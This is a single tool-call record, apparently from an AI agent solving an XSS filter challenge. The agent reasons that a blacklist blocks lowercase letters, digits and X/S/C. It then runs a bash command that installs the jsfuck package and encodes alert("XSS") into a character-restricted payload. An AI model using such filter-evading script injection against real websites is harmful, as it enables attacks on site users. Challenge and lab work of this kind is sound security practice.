# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"黑名单禁所有小写字母、数字与 X/S/C，JSFuck 只用 []()!+ 构造任意代码，符合允许字符集；安装并生成 payload","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"mkdir -p /tmp/jsf \u0026\u0026 cd /tmp/jsf \u0026\u0026 npm install jsfuck --no-audit --no-fund 2\u003e\u00261 | tail -2 \u0026\u0026 node -e \"const jsfuck=require('jsfuck'); const out=jsfuck.JSFuck.encode('alert(\\\"XSS\\\")'); console.log(out.length); console.log(out.slice(0,200));\"","timeout":90},"identifier":"install_jsfuck"}
```

